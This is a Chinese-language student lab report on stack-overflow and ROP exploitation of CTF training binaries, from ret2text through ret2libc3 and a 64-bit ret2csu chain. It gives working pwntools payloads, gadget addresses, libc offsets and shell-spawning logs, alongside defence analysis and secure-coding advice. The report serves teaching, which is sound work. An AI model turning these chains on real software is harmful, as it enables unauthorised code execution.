# 实验二（2A）ROP 与栈溢出利用实验报告

**课程**：软件安全（SSS）
**实验**：Lab 2A — ROP 与栈溢出利用
**姓名**：刘爽　**学号**：202628013229057
**日期**：2026 年 12 月 7 日
**Git 仓库**：[SusieLynn9/UCAS_SSSLab](https://github.com/SusieLynn9/UCAS_SSSLab/tree/lab-2a-rop-stack-overflow-exploitation)　**分支**：`lab-2a-rop-stack-overflow-exploitation`

---

## 目录

1. 实验概述
2. 背景知识
3. 基础案例：从 ret2text 到 ret2libc3
4. 附加题：64 位 ret2csu（HITCON level5）
5. 防护机制对照与绕过分析
6. 问题排查与工程细节
7. 总结
8. 参考文献
附录 A　目录结构
附录 B　复现方法
附录 C　地址与偏移速查表

---

## 1 实验概述

### 1.1 实验目标

本实验围绕 32 位 Linux 栈溢出，完成从“跳到程序自带后门”到“泄漏 libc 后调用 system”的完整 ROP 进阶链条，并额外完成一个 64 位 ret2csu 案例：

- ret2text：返回程序 `.text` 段中已有的 `system("/bin/sh")` 调用序列；
- ret2shellcode：把 shellcode 写入可执行的数据区并跳转执行；
- ret2syscall：用 ROP gadget 拼出 `execve("/bin/sh", NULL, NULL)` 系统调用；
- ret2libc1：程序自带 `system@plt` 与 `/bin/sh`，手工构造 cdecl 栈帧；
- ret2libc2：程序没有 `/bin/sh`，先用 `gets` 写入 `buf2`，再 `system(buf2)`；
- ret2libc3：泄漏 GOT 中的 libc 地址，计算 libc 基址后两阶段 getshell；
- 附加题 ret2csu：在 64 位、无 `pop rdx` 的程序中，利用 `__libc_csu_init` 的通用 gadget 调用 `write`/`read`/`execve`。

所有案例均给出真实运行日志；所有地址、偏移均由 `readelf`/`objdump`/`gdb` 与 pwntools 交叉验证，而不是照抄博客。

### 1.2 实验环境

实验在两种环境中完成，二者互补：

| 用途 | 环境 | 内核 / libc | 说明 |
|---|---|---|---|
| 主要复现环境 | macOS + Docker Desktop，`linux/amd64` 容器 | Ubuntu 20.04，glibc 2.31 | Dockerfile 固定工具链；6 个非 shellcode 案例在此运行 |
| 动态调试 / ret2shellcode | 原生 x86_64 Linux 云主机 | Linux 6.6，glibc 2.35 | gdb 可正常读写 32 位寄存器；支持 `READ_IMPLIES_EXEC` |

工具版本：

```text
pwntools 4.15.1
binutils 2.34（as / objdump / readelf / nm）
gcc 9.4（容器，支持 -m32）；gcc 11.4（云主机）
gdb 12.1（云主机）
ROPgadget（随镜像安装）
```

Docker 镜像基于 `ubuntu:20.04`，安装 `gcc-multilib`、`libc6-i386`、`binutils`、`gdb`、`patchelf` 与 pwntools。所有题目二进制只读挂载到 `/pwn/binaries`。

### 1.3 实验方法

每个案例遵循同一套流程，保证结论可复现：

1. `checksec` 确认 RELRO / Canary / NX / PIE；
2. `objdump -d` 或 IDA 定位漏洞函数、缓冲区、调用点；
3. 用 gdb 在 `gets`/`read` 调用点读取 `ebp/esp`，动态测量“缓冲区到返回地址”的偏移；
4. 用 pwntools 构造 payload，先用 cyclic 确认 EIP 可控，再替换为目标地址/ROP 链；
5. 运行 exploit，执行 `echo PWNED; id; uname -m` 作为成功判据；
6. 对照保护机制解释“为什么这条链可行”，并记录失败尝试与修正过程。

---

## 2 背景知识

### 2.1 i386 函数调用与栈帧

32 位 Linux 使用 cdecl 调用约定：参数从右向左压栈，返回值在 `eax`，调用者负责清理参数。进入函数后典型序言为：

```asm
push ebp
mov  ebp, esp
sub  esp, 0x...
```

此时 `[ebp]` 是调用者的 `ebp`，`[ebp+4]` 是返回地址。局部数组 `buf` 位于 `ebp` 之下。若 `gets(buf)` 不限制长度，就可以从 `buf` 一直写到 `[ebp+4]`，覆盖返回地址。

关键点：**用 `ret` 进入一个函数时，栈布局与 `call` 进入不同**。`ret` 只弹出返回地址，不会压入新的返回地址；因此若直接返回到 `system@plt`，必须自己布置：

```text
[system@plt] [system 的返回地址] [system 的参数]
```

这就是 ret2libc1/2 中“假返回地址”存在的原因。

### 2.2 x86-64 System V ABI

64 位下前六个整型参数依次放在 `rdi, rsi, rdx, rcx, r8, r9`，返回值在 `rax`。因此 64 位 ROP 的核心是寻找：

```asm
pop rdi; ret
pop rsi; ret
pop rdx; ret
```

本题 level5 中没有 `pop rdx; ret`，这正是 ret2csu 要解决的问题。

### 2.3 PLT/GOT、ASLR 与 NX

- **PLT/GOT**：动态链接函数在程序中通过 `func@plt` 跳转到 GOT 表项；首次调用后 GOT 中保存真实 libc 地址。Partial RELRO 下 GOT 可读，`puts(puts@got)` 可以泄漏 libc。
- **ASLR**：栈、libc、堆的基址随机化；但非 PIE 程序的代码段固定，PLT 地址固定。
- **NX**：数据页不可执行。ret2shellcode 依赖“数据段可执行”的旧语义；NX 开启后必须转向 ROP 或 `mprotect`。
- **Canary**：栈保护，覆盖返回地址前会检查 `fs:0x14` 处的金丝雀；本题所有二进制均未开启。
- **PIE**：代码段随机化；本题基础题均未开启，level5 也未开启。

### 2.4 本次用到的 pwntools 能力

```python
elf.plt["system"]          # PLT 地址
elf.got["puts"]            # GOT 地址
elf.symbols["buf2"]        # 符号地址
next(elf.search(b"/bin/sh"))
flat(...)                  # 按小端打包并拼接
asm(shellcraft.sh())       # 生成 shellcode
u32(p.recv(4))             # 解析 32 位泄漏
u64(p.recv(8))             # 解析 64 位泄漏
```

---

## 3 基础案例：从 ret2text 到 ret2libc3

### 3.1 ret2text：返回已有的 `system("/bin/sh")`

#### 3.1.1 程序与保护

`ret2text.c` 中 `secure()` 在猜中随机数时执行 `system("/bin/sh")`，但随机数不可预测。真正的“后门”不是逻辑，而是编译后的指令序列：

```c
void secure(void) {
    int secretcode, input;
    srand(time(NULL));
    secretcode = rand();
    scanf("%d", &input);
    if (input == secretcode)
        system("/bin/sh");
}
```

保护信息：

```text
RELRO: Partial RELRO    Canary: No    NX: Enabled
PIE: No PIE (0x8048000)  Stripped: No
```

#### 3.1.2 关键反汇编

```asm
0804863a:  mov dword ptr [esp], 0x8048763   ; "/bin/sh"
08048641:  call 0x8048490 <system@plt>
08048646:  leave
08048647:  ret
```

`0x0804863a` 是一条“自带参数”的调用序列：它先把 `/bin/sh` 放到 `[esp]`，再 `call system`。因此 payload 不需要再伪造 `system` 的返回地址和参数，只需要把返回地址改成 `0x0804863a`。

#### 3.1.3 偏移测量

gdb 在 `call gets` 处测得：

```text
ebp=0xffff5108  esp=0xffff5080  buf=esp+0x1c  offset=112
```

`buf` 距 `saved ebp` 为 `0x6c = 108` 字节（100 字节数组 + 8 字节编译器填充），再加 4 字节 saved ebp，返回地址偏移为 `0x6c + 4 = 0x70 = 112`。这与“100 + 4 = 104”的直觉不同，说明**偏移必须动态测量，不能只看源码数组长度**。

#### 3.1.4 Payload

```python
payload = b"A" * 112 + p32(0x0804863a)
```

| 偏移 | 内容 | 说明 |
|---|---|---|
| 0x00–0x6f | `A` × 112 | 覆盖 buf、填充与 saved ebp |
| 0x70 | `0x0804863a` | 返回地址，进入 `mov [esp], "/bin/sh"; call system` |

运行结果：

```text
Maybe I will tell you next time !PWNED
uid=0(root) gid=0(root) groups=0(root)
x86_64
[+] 验证标记 PWNED 已出现，exploit 成功
```

shell 退出后进程因 `leave` 使用了被覆盖的 `ebp` 而崩溃（SIGSEGV），但此时命令已经执行，不影响利用。这也是 ret2text 与 ret2libc 的典型现象。

---

### 3.2 ret2shellcode：把 shellcode 写进 buf2

#### 3.2.1 程序与保护

```c
char buf2[100];

int main(void) {
    char buf[100];
    printf("No system for you this time !!!\n");
    gets(buf);
    strncpy(buf2, buf, 100);
    printf("bye bye ~");
    return 0;
}
```

保护：

```text
RELRO: Partial RELRO    Canary: No
NX: NX enabled on new kernels
PIE: No PIE (0x8048000)
Stack: Executable       RWX: Has RWX segments
```

`gets` 先把输入读入栈上的 `buf`，`strncpy` 再把前 100 字节复制到全局 `.bss` 的 `buf2`（`0x0804a080`）。返回地址覆盖为 `buf2` 后，程序就会在 `buf2` 上执行。

#### 3.2.2 NX 语义与运行环境差异（重要）

`checksec` 同时给出 “NX enabled on new kernels” 与 “Stack: Executable / RWX”，说明该二进制请求了可执行栈（`GNU_STACK=RWE`），但 `.bss` 本身位于 RW 段。它能在旧环境执行，依赖 32 位 Linux 的 `READ_IMPLIES_EXEC` 语义：当进程带有该 personality 标志时，所有可读映射都带执行权限。

- 在原生 x86_64 Linux 上，`setarch -X ./ret2shellcode` 打开 `READ_IMPLIES_EXEC` 后，`buf2` 可执行，exploit 成功；
- 在 Apple Silicon 的 Docker Desktop 中，32 位程序由 qemu 用户态模拟执行，qemu 不实现该 personality，`.bss` 始终是 `rw-p`，因此原版 exploit 在容器内会段错误。

这不是 payload 写错，而是执行环境的内核语义差异。报告如实保留两种环境的结果，脚本提供 `--compat` 选项在原生 Linux 上复现旧语义。

#### 3.2.3 Payload 与结果

```python
shellcode = asm(shellcraft.sh())          # 44 字节
payload = shellcode.ljust(112, b"\x90") + p32(0x0804a080)
```

| 偏移 | 内容 |
|---|---|
| 0x00–0x2b | `shellcraft.sh()`（44 字节，`execve("/bin/sh", 0, 0)`） |
| 0x2c–0x6f | `NOP` 填充至 112 字节 |
| 0x70 | `p32(buf2)` = `0x0804a080` |

原生环境运行结果：

```text
bye bye ~PWNED
uid=1234(user) gid=1234(user) groups=1234(user)
x86_64
[+] 验证标记 PWNED 已出现，exploit 成功
```

---

### 3.3 ret2syscall：用 gadget 拼出 execve

#### 3.3.1 程序与保护

`ret2syscall.c` 只做 `gets(buf)`，没有 `system`，也没有可执行栈。但它静态链接，代码段中能找到大量 gadget；同时全局变量 `char *shell = "/bin/sh"` 把字符串留在了 `.rodata`：

```c
char *shell = "/bin/sh";
int main(void) {
    char buf[100];
    printf("This time, no system() and NO SHELLCODE!!!\n");
    printf("What do you plan to do?\n");
    gets(buf);
    return 0;
}
```

保护：

```text
RELRO: Partial RELRO    Canary: No    NX: Enabled
PIE: No PIE (0x8048000)
```

#### 3.3.2 Gadget 表

| Gadget / 数据 | 地址 | 字节校验 |
|---|---|---|
| `pop eax; ret` | `0x080bb196` | `58 c3` |
| `pop edx; pop ecx; pop ebx; ret` | `0x0806eb90` | `5a 59 5b c3` |
| `int 0x80` | `0x08049421` | `cd 80` |
| `"/bin/sh"` | `0x080be408` | `2f 62 69 6e 2f 73 68 00` |

脚本在运行前用 `elf.read(addr, n)` 校验这些字节，避免地址抄错或二进制版本不一致。

#### 3.3.3 系统调用约定

i386 的 `execve` 系统调用号为 11：

```text
eax = 11
ebx = &"/bin/sh"      # filename
ecx = 0               # argv = NULL
edx = 0               # envp = NULL
int 0x80
```

#### 3.3.4 Payload

```python
payload = flat(
    b"A" * 112,
    p32(0x080bb196), p32(11),
    p32(0x0806eb90), p32(0), p32(0), p32(0x080be408),
    p32(0x08049421),
)
```

栈布局：

```text
[112 A]
[pop eax; ret] [11]
[pop edx; pop ecx; pop ebx; ret] [0] [0] [&"/bin/sh"]
[int 0x80]
```

运行结果：

```text
PWNED
uid=0(root) gid=0(root) groups=0(root)
x86_64
[+] 验证标记 PWNED 已出现，exploit 成功
```

---

### 3.4 ret2libc1：手工构造 system 的 cdecl 栈帧

#### 3.4.1 程序与保护

```c
char *shell = "/bin/sh";
char buf2[100];

int main(void) {
    char buf1[100];
    printf("RET2LIBC >_<\n");
    gets(buf1);
    return 0;
}
```

程序没有调用 `system("/bin/sh")` 的逻辑（`secure` 里是 `system("shell!?")`），但全局 `shell` 让 `/bin/sh` 留在 `.rodata`；动态链接又提供了 `system@plt`。

保护：Partial RELRO / No canary / NX / No PIE。

#### 3.4.2 关键地址

| 符号 | 地址 |
|---|---|
| `system@plt` | `0x08048460` |
| `"/bin/sh"` | `0x08048720` |
| 返回地址偏移 | `112` |

#### 3.4.3 栈帧

用 `ret` 进入 `system` 时，`system` 认为 `[esp]` 是返回地址、`[esp+4]` 是第一个参数：

```text
[112 A] [system@plt] [fake_ret = 0xdeadbeef] [&"/bin/sh"]
```

`fake_ret` 只是为了让 `system` 的 `ret` 有东西可弹；shell 退出后进程会跳到 `0xdeadbeef` 崩溃，不影响命令执行。

运行结果：

```text
PWNED
uid=0(root) gid=0(root) groups=0(root)
x86_64
[+] 验证标记 PWNED 已出现，exploit 成功
```

---

### 3.5 ret2libc2：先用 gets 写入 `/bin/sh`，再 system

#### 3.5.1 程序与保护

```c
char buf2[100];
int main(void) {
    char buf1[100];
    printf("Something surprise here, but I don't think it will work.\n");
    printf("What do you think ?");
    gets(buf1);
    return 0;
}
```

程序既没有 `/bin/sh` 字符串，也没有 `system("/bin/sh")` 逻辑，但有 `gets@plt`、`system@plt` 和可写的 `buf2`（`0x0804a080`）。思路是：

1. 第一段 ROP 调用 `gets(buf2)`，把 `/bin/sh` 写进 `buf2`；
2. `gets` 返回后调用 `system(buf2)`。

保护：Partial RELRO / No canary / NX / No PIE。

#### 3.5.2 方案 A：不加 gadget，直接拼接

```text
偏移 0x00–0x6f : 112 A
偏移 0x70      : gets@plt
偏移 0x74      : system@plt     ← gets 的返回地址
偏移 0x78      : buf2           ← gets 的参数
偏移 0x7c      : buf2           ← system 的参数
```

`gets` 返回时 `ret` 弹出 `system@plt`，`esp` 指向 `0x78`；此时 `system` 的返回地址是 `[esp] = buf2`，第一个参数是 `[esp+4] = buf2`。也就是说，`gets` 的参数槽同时充当了 `system` 的返回地址槽，最后再补一个 `buf2` 作为真正的参数。

```python
payload = flat(b"A"*112, p32(gets), p32(system), p32(buf2), p32(buf2))
p.sendline(payload)
p.sendline(b"/bin/sh\x00")
```

#### 3.5.3 方案 B：用 `pop ebx; ret` 平衡栈

```text
[112 A] [gets@plt] [pop_ebx] [buf2] [system@plt] [0xdeadbeef] [buf2]
```

`gets` 返回后先 `pop ebx` 弹掉参数 `buf2`，再 `ret` 到 `system`；`system` 的返回地址为 `0xdeadbeef`，参数为 `buf2`。方案 B 更直观，但多依赖一个 gadget；方案 A 更短。两种方案均在 Docker 中验证成功。

| 方案 | payload 长度 | 依赖 | 结果 |
|---|---|---|---|
| A | 128 字节 | 无额外 gadget | PWNED |
| B | 136 字节 | `pop ebx; ret` (`0x0804843d`) | PWNED |

运行结果（方案 A）：

```text
PWNED
uid=0(root) gid=0(root) groups=0(root)
x86_64
[+] 验证标记 PWNED 已出现，exploit 成功
```

---

### 3.6 ret2libc3：泄漏 GOT，计算 libc 基址

#### 3.6.1 程序与保护

```c
char buf2[100];
int main(void) {
    char buf1[100];
    printf("No surprise anymore, system disappeard QQ.\n");
    printf("Can you find it !?");
    gets(buf1);
    return 0;
}
```

程序没有 `system`，也没有 `/bin/sh`；但导入了 `puts`，且 Partial RELRO 允许读 GOT。系统开启 ASLR，libc 基址每次运行不同。

保护：Partial RELRO / No canary / NX / No PIE。

#### 3.6.2 两阶段设计

阶段 1：调用 `puts(puts@got)` 打印 `puts` 的运行时地址，然后返回 `main` 再次触发 `gets`：

```python
payload1 = flat(b"A"*112, p32(puts_plt), p32(main), p32(puts_got))
p.sendlineafter(b"!?", payload1)
puts_addr = u32(p.recv(4))
libc_base = puts_addr - libc.symbols["puts"]
```

阶段 2：用 libc 基址计算 `system` 与 `/bin/sh`，再次溢出：

```python
payload2 = flat(b"A"*104, p32(system), p32(0xdeadbeef), p32(binsh))
p.sendlineafter(b"!?", payload2)
```

#### 3.6.3 为什么第二次偏移是 104 而不是 112

`main` 的序言包含：

```asm
and esp, 0xfffffff0
add esp, 0xffffff80
lea eax, [esp+0x1c]
```

`and esp, -16` 会把栈指针对齐到 16 字节，因此 `buf` 相对 `ebp` 的距离取决于进入 `main` 时 `esp` 的低 4 位。第一次由 `__libc_start_main` 调用 `main` 时，`ebp - buf = 0x6c`，偏移 112；第二次通过 `ret` 返回 `main` 时，栈位置变化，`ebp - buf = 0x64`，偏移 104。gdb 实测：

```text
1st ebp=0xffff5108 esp=0xffff5080 offset=112
2nd ebp=0xffff5110 esp=0xffff5090 offset=104
```

这也是为什么“第一次能打通、第二次打不通”时，应该先怀疑栈对齐而不是 libc 偏移。

#### 3.6.4 libc 偏移（Ubuntu 20.04 / glibc 2.31）

| 符号 | offset |
|---|---|
| `puts` | `0x0006d1e0` |
| `system` | `0x00041360` |
| `"/bin/sh"` | `0x0018c363` |

运行日志（Docker）：

```text
泄漏 puts = 0x408a51e0
libc_base = 0x40838000 (页对齐: True)
system    = 0x40879360
/bin/sh   = 0x409c4363
阶段 2 偏移 = 104
PWNED
uid=0(root) gid=0(root) groups=0(root)
```

`libc_base & 0xfff == 0` 是泄漏正确的重要判据；脚本把它写成 `check()`，避免在错误基址上继续构造。

---

## 4 附加题：64 位 ret2csu（HITCON level5）

> 题目来源：CTF-Wiki “中级 ROP” 示例，HITCON Training level5。  
> 该节为附加题主体，包含题目分析、gadget 原理、三阶段利用、完整 payload 与运行结果。

### 4.1 题目与保护

`level5.c`：

```c
#undef _FORTIFY_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void vulnerable_function() {
    char buf[128];
    read(STDIN_FILENO, buf, 512);
}

int main(int argc, char** argv) {
    write(STDOUT_FILENO, "Hello, World\n", 13);
    vulnerable_function();
}
```

`read` 允许写入 512 字节，而 `buf` 只有 128 字节，典型的栈溢出。

保护：

```text
RELRO: Partial RELRO    Canary: No    NX: Enabled
PIE: No PIE (0x400000)  Stripped: No
```

关键地址：

| 符号 | 地址 |
|---|---|
| `vulnerable_function` | `0x400566` |
| `main` | `0x400587` |
| `write@got` | `0x601018` |
| `read@got` | `0x601020` |
| `.bss` | `0x601040` |
| `csu_end` (`pop rbx; ...; ret`) | `0x40061a` |
| `csu_front` (`mov rdx, r13; ...; call`) | `0x400600` |

偏移：`buf[128] + saved rbp[8] = 136`，gdb 实测 `rbp+8 - (rbp-0x80) = 136`。

### 4.2 为什么需要 ret2csu

64 位函数调用依赖寄存器传参。要调用 `write(1, write_got, 8)`，需要：

```text
rdi = 1
rsi = write_got
rdx = 8
```

但 level5 的代码里没有 `pop rdi; ret`、`pop rsi; ret`、`pop rdx; ret` 这样的完整 gadget。`__libc_csu_init` 是 GCC 为静态初始化数组生成的通用函数，编译器会给它生成一段“批量传参 + 间接调用”的代码，正好可以被拆成两段 gadget：

```asm
400600 <+0x40>:
  mov  rdx, r13
  mov  rsi, r14
  mov  edi, r15d
  call QWORD PTR [r12+rbx*8]
  add  rbx, 0x1
  cmp  rbx, rbp
  jne  400600
400616:
  add  rsp, 0x8
40061a:
  pop  rbx
  pop  rbp
  pop  r12
  pop  r13
  pop  r14
  pop  r15
  ret
```

`csu_end`（`0x40061a`）负责从栈上弹出 6 个值到 `rbx/rbp/r12/r13/r14/r15`，然后 `ret` 到 `csu_front`（`0x400600`）。`csu_front` 把 `r13/r14/r15d` 分别送进 `rdx/rsi/edi`，再执行 `call [r12 + rbx*8]`。

### 4.3 gadget 的约束与 0x38 填充

`csu_front` 在 `call` 之后还有一段收尾逻辑：

1. `add rbx, 1`；
2. `cmp rbx, rbp`；
3. 若不等则跳回 `400600`，形成循环；
4. 若相等则 `add rsp, 8`，再弹 6 个寄存器，最后 `ret`。

为了让 `call` 只执行一次并顺利返回，取：

```text
rbx = 0
rbp = 1
```

第一次进入 `csu_front` 时 `call [r12 + 0]`；之后 `rbx` 变为 1，与 `rbp` 相等，循环不成立，继续执行 `add rsp, 8`。因此 `csu_front` 之后要跳过：

```text
8 字节（add rsp, 8 跳过）
+ 6 × 8 字节（pop rbx/rbp/r12/r13/r14/r15）
= 56 字节 = 0x38
```

然后才是 `last`（本次调用的返回地址）。少一个字节都会导致 `ret` 落到错误位置。

### 4.4 三阶段利用

由于一次 csu 调用只能控制 `rdx/rsi/edi` 和一个间接调用目标，且调用后程序会返回到我们指定的地址，最自然的做法是“每次调用后返回 `main`，重新触发 `read`”：

| 阶段 | 调用 | 参数 | 目的 |
|---|---|---|---|
| 1 | `write` | `rdi=1, rsi=write_got, rdx=8` | 泄漏 `write` 的 libc 地址 |
| 2 | `read` | `rdi=0, rsi=bss, rdx=16` | 把 `execve` 地址与 `/bin/sh` 写入 `.bss` |
| 3 | `execve` | `rdi=bss+8, rsi=0, rdx=0` | 执行 `execve("/bin/sh", NULL, NULL)` |

#### 4.4.1 阶段 1：泄漏 write

调用参数：

```text
r12 = write@got   → call [write@got] = write
r13 = 8           → rdx = 8
r14 = write@got   → rsi = write@got
r15 = 1           → rdi = 1
```

payload：

```python
csu(0, 1, write_got, 8, write_got, 1, main)
```

`write(1, write_got, 8)` 把 8 字节的 `write` 地址写到 stdout；返回 `main` 后再次打印 `Hello, World` 并进入 `read`。

#### 4.4.2 阶段 2：写入 execve 与 /bin/sh

调用：

```text
r12 = read@got    → call [read@got] = read
r13 = 16          → rdx = 16
r14 = bss         → rsi = bss
r15 = 0           → rdi = 0
```

payload：

```python
csu(0, 1, read_got, 16, bss, 0, main)
```

随后发送 16 字节：

```text
[bss + 0x00] p64(execve_addr)
[bss + 0x08] "/bin/sh\x00"
```

#### 4.4.3 阶段 3：执行 execve

调用：

```text
r12 = bss          → call [bss] = execve
r13 = 0            → rdx = 0
r14 = 0            → rsi = 0
r15 = bss + 8      → rdi = "/bin/sh"
```

payload：

```python
csu(0, 1, bss, 0, 0, bss + 8, main)
```

`execve("/bin/sh", NULL, NULL)` 成功后会替换当前进程，不再返回。

### 4.5 完整 csu 构造函数

```python
OFFSET = 0x80 + 8       # 136
CSU_FRONT = 0x400600
CSU_END = 0x40061A

def csu(rbx, rbp, r12, r13, r14, r15, last):
    return flat(
        b"A" * OFFSET,
        p64(CSU_END),
        p64(rbx), p64(rbp), p64(r12), p64(r13), p64(r14), p64(r15),
        p64(CSU_FRONT),
        b"B" * 0x38,
        p64(last),
    )
```

单次 payload 长度为：

```text
136（填充）+ 8（csu_end）+ 48（6 个参数）+ 8（csu_front）
+ 56（0x38 收尾）+ 8（last）= 264 字节
```

`read` 一次最多读 512 字节，264 字节完全足够，且不需要换行符。

### 4.6 地址计算与运行结果

Docker（glibc 2.31）实测：

```text
write@got = 0x601018, read@got = 0x601020, main = 0x400587, bss = 0x601040
libc: write=0x10e280 execve=0xe3170
泄漏 write = 0x7fffff6e6280
libc_base = 0x7fffff5d8000 (页对齐: True)
execve    = 0x7fffff6bb170
PWNED
uid=0(root) gid=0(root) groups=0(root)
x86_64
[+] 验证标记 PWNED 已出现，exploit 成功
```

计算过程：

```text
libc_base = 0x7fffff6e6280 - 0x10e280 = 0x7fffff5d8000
execve    = 0x7fffff5d8000 + 0xe3170 = 0x7fffff6bb170
```

### 4.7 为什么用 execve 而不是 system

- `system` 内部会 `fork`/`execve("/bin/sh", "-c", cmd)`，依赖环境变量与合法的栈布局；本题经过多次 `read`/`write` 调用后栈上缺少稳定的环境指针，且 64 位 `system` 内部可能使用 `movaps`，对 16 字节栈对齐敏感，容易在 `system` 内部崩溃。
- `execve` 是 libc 的直接系统调用封装，只需要 `filename/argv/envp` 三个参数，不依赖环境变量，控制链更短、更稳定。
- 本题的程序本身没有 `"/bin/sh"` 字符串，`execve` 方案顺便把字符串写进 `.bss`，不需要再搜索 libc 中的字符串。

### 4.8 与 32 位 ret2libc 的对比

| 维度 | 32 位 ret2libc | 64 位 ret2csu |
|---|---|---|
| 参数传递 | 栈 | 寄存器 `rdi/rsi/rdx` |
| 关键难点 | 构造 cdecl 栈帧 | 缺少 `pop rdx; ret` |
| 解决方式 | 直接 `system@plt` 或 `gets` 写字符串 | `__libc_csu_init` 通用 gadget |
| 泄漏方式 | `puts(puts@got)` | `write(1, write@got, 8)` |
| 最终调用 | `system("/bin/sh")` | `execve("/bin/sh", 0, 0)` |
| 栈对齐 | 不敏感 | 敏感，需控制 `rsp` |

### 4.9 进一步利用的可能性

- **one_gadget**：泄漏 libc 后直接跳到 `execve("/bin/sh", ...)` 的 one-gadget，省略第三阶段；但约束条件较多。
- **ret2dlresolve**：在 64 位下伪造 `Elf64_Rela`/`Elf64_Sym`，解析 `system` 并调用；不需要泄漏 libc。
- **SROP**：用 `sigreturn` 设置全套寄存器，适合缺少 gadget 的场景。
- **栈迁移**：`leave; ret` 把栈迁到 `.bss`，在空间不足时构造更长的链。

这些方向都建立在“控制返回地址 + 控制寄存器 + 控制内存”这三个基本能力之上，与本次 ret2csu 的思路一致。

---

## 5 防护机制对照与绕过分析

| 案例 | NX | ASLR | PIE | Canary | RELRO | 绕过关键 |
|---|---|---|---|---|---|---|
| ret2text | 开 | 开 | 关 | 无 | Partial | 复用 `.text` 中现成的 `system("/bin/sh")` 序列 |
| ret2shellcode | 关* | 开 | 关 | 无 | Partial | `.bss` 可执行（旧内核语义） |
| ret2syscall | 开 | 开 | 关 | 无 | Partial | 静态二进制中的 `pop/int 0x80` gadget |
| ret2libc1 | 开 | 开 | 关 | 无 | Partial | 固定 `system@plt` + 固定 `/bin/sh` |
| ret2libc2 | 开 | 开 | 关 | 无 | Partial | `gets` 写 `buf2`，再 `system(buf2)` |
| ret2libc3 | 开 | 开 | 关 | 无 | Partial | `puts@got` 泄漏 libc 基址 |
| ret2csu | 开 | 开 | 关 | 无 | Partial | `write@got` 泄漏 + csu 通用 gadget |

\* ret2shellcode 的 NX 状态取决于内核是否实现 `READ_IMPLIES_EXEC`；二进制本身请求了可执行栈，`.bss` 并不是天然的 RWX 段。

从防御角度看，这些案例分别被以下机制阻断：

- **Canary**：所有 `gets`/`read` 溢出在覆盖返回地址前都会破坏金丝雀，`__stack_chk_fail` 直接终止；本题全部未开启。
- **PIE**：ret2text 的 `0x0804863a`、ret2libc1 的 `system@plt` 都会随机化；需要先泄漏代码基址。
- **Full RELRO**：GOT 只读，ret2libc3/ret2csu 的“读 GOT 泄漏”仍然可行（读不受影响），但“写 GOT 劫持”会被阻断。
- **NX**：ret2shellcode 失效；需要 ROP、`mprotect` 或 JIT 喷射。
- **CET / Shadow Stack**：`ret` 的目标必须与 `call` 压入的返回地址匹配，传统 ROP 链会失败；需要转向 JOP/COP 或数据导向攻击。
- **seccomp**：即使拿到 `execve`，也可能被过滤；需要 `open/read/write` 的 ORW 链。

安全编码建议：禁用 `gets`，使用 `fgets`/`read` 并检查长度；编译时开启 `-fstack-protector-strong`、`-fPIE -pie`、`-Wl,-z,relro,-z,now`、`-z noexecstack`；对输入长度做严格校验。

---

## 6 问题排查与工程细节

### 6.1 ret2syscall 二进制不完整

仓库中最初的 `binaries/ret2syscall` 只有 272192 字节，`readelf` 报 “missing section headers”，`ROPgadget` 无法正常枚举 gadget。对照 CTF-Wiki 官方 `rop` 二进制（735740 字节）后确认是下载不完整。处理方式：

1. 保留原文件到 `binaries/legacy/ret2syscall.broken`；
2. 从 CTF-Wiki `ctf-challenges` 仓库重新获取官方 `rop`，命名为 `ret2syscall`；
3. 用 `elf.read()` 校验 `pop eax; ret`、`pop edx; pop ecx; pop ebx; ret`、`int 0x80` 与 `/bin/sh` 的字节，再运行 exploit。

### 6.2 Apple Silicon 下 gdb 无法读取 32 位寄存器

在 Docker（`linux/amd64`，Apple Silicon）中执行 gdb，任意 `info registers` 都返回：

```text
Couldn't get registers: Input/output error.
```

原因是 32 位程序由 qemu 用户态模拟执行，qemu 对 `ptrace` 的寄存器读写支持不完整，不是权限或 gdb 安装问题。解决方式：把 gdb 调试放到原生 x86_64 Linux（云主机）上完成；偏移测量结果与容器内 exploit 的实际偏移一致（112/104），说明结论可信。

### 6.3 ret2shellcode 在容器内失败

容器内直接运行 ret2shellcode 会在 `ret` 到 `buf2` 后立即 SIGSEGV；`/proc/self/maps` 显示 `buf2` 所在段为 `rw-p`。在原生 Linux 上用 `setarch -X` 打开 `READ_IMPLIES_EXEC` 后成功。结论：这是 qemu 用户态与内核 personality 的差异，不是 payload 错误。脚本保留 `--compat` 开关，并在报告中明确标注运行环境。

### 6.4 ret2libc3 第二阶段偏移

最初按 112 构造第二阶段，程序在 `system` 前崩溃；gdb 连续两次命中断点后看到 `1st offset=112`、`2nd offset=104`。原因在 3.6.3 已述：`and esp, -16` 使第二次进入 `main` 时 `buf` 与 `ebp` 的距离缩短 8 字节。改用 104 后成功。

### 6.5 ret2libc2 方案 A 的栈布局

最初只写了 `[gets][system][buf2]`，少了 system 的参数槽，导致 `system` 读取到错误指针。补成 `[gets][system][buf2][buf2]` 后成功；这也说明“用 ret 进入函数”与“用 call 进入函数”的栈布局差异必须显式建模。

### 6.6 libc 版本匹配

ret2libc3 与 ret2csu 都必须使用**运行时实际加载的 libc** 的偏移。脚本通过 `ELF("/lib32/libc.so.6")` 与 `ELF("/lib/x86_64-linux-gnu/libc.so.6")` 动态读取，而不是硬编码博客中的旧版本偏移。容器（2.31）与云主机（2.35）的日志数值不同，但方法一致。

---

## 7 总结

本实验从最简单的“覆盖返回地址跳到后门”开始，逐步过渡到“复用 PLT”“构造系统调用”“泄漏 libc 基址”，最后在 64 位下用 `__libc_csu_init` 解决“缺少 `pop rdx`”的问题。核心收获可以归纳为三点：

1. **ROP 的本质是控制流与数据流的组合**：返回地址决定“下一步执行哪里”，栈上的布局决定“函数看到什么参数”。32 位靠栈，64 位靠寄存器，但建模方法相同。
2. **偏移和地址必须动态验证**：源码里的 `char buf[100]` 不等于偏移 100；编译器填充、`and esp, -16`、二次进入函数都会改变布局。gdb 断点 + 字节校验是最可靠的手段。
3. **保护机制决定利用路径**：NX 把“写代码”变成“拼 gadget”，ASLR 把“固定地址”变成“先泄漏”，PIE 把“代码地址”也随机化，Canary 则直接切断“覆盖返回地址”这条路。理解每一层保护，才能解释 payload 为什么长这样。

附加题的 ret2csu 让我第一次完整地把“通用 gadget + 三阶段内存布局 + libc 泄漏”串起来；相比直接背 payload，更重要的是理解 `rbx/rbp` 的循环约束、`0x38` 填充的来源，以及为什么 `execve` 比 `system` 更稳。这些细节也是 CTF 中区分“能打通”和“讲得清楚”的关键。

---

## 8 参考文献

